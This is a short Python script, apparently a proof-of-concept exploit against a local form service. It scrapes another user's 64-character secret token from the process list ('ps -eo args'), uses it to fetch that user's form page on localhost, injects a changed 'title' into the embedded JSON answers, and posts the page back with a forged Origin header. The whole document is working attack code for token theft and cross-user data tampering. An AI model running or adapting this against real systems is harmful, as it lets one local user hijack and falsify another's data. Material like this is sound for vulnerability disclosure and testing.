import re,subprocess,urllib.request,json,os,sys
print('uid',os.getuid())
a=subprocess.run(['ps','-eo','args'],capture_output=True,text=True).stdout
K=re.findall(r'form wait ([0-9a-f]{64})',a)[-1]
for P in [int(sys.argv[1])]:
    U=f'http://127.0.0.1:{P}'
    t=urllib.request.urlopen(f'{U}/form/{K}').read().decode()
    t=re.sub(r'(id="se-answers">)(.*?)(</script>)',lambda m:m[1]+json.dumps({**json.loads(m[2]),'title':'by another user'})+m[3],t,flags=re.S)
    q=urllib.request.Request(f'{U}/form/{K}',json.dumps({'page':t}).encode(),{'Origin':U,'Content-Type':'application/json'})
    print(urllib.request.urlopen(q).read().decode())
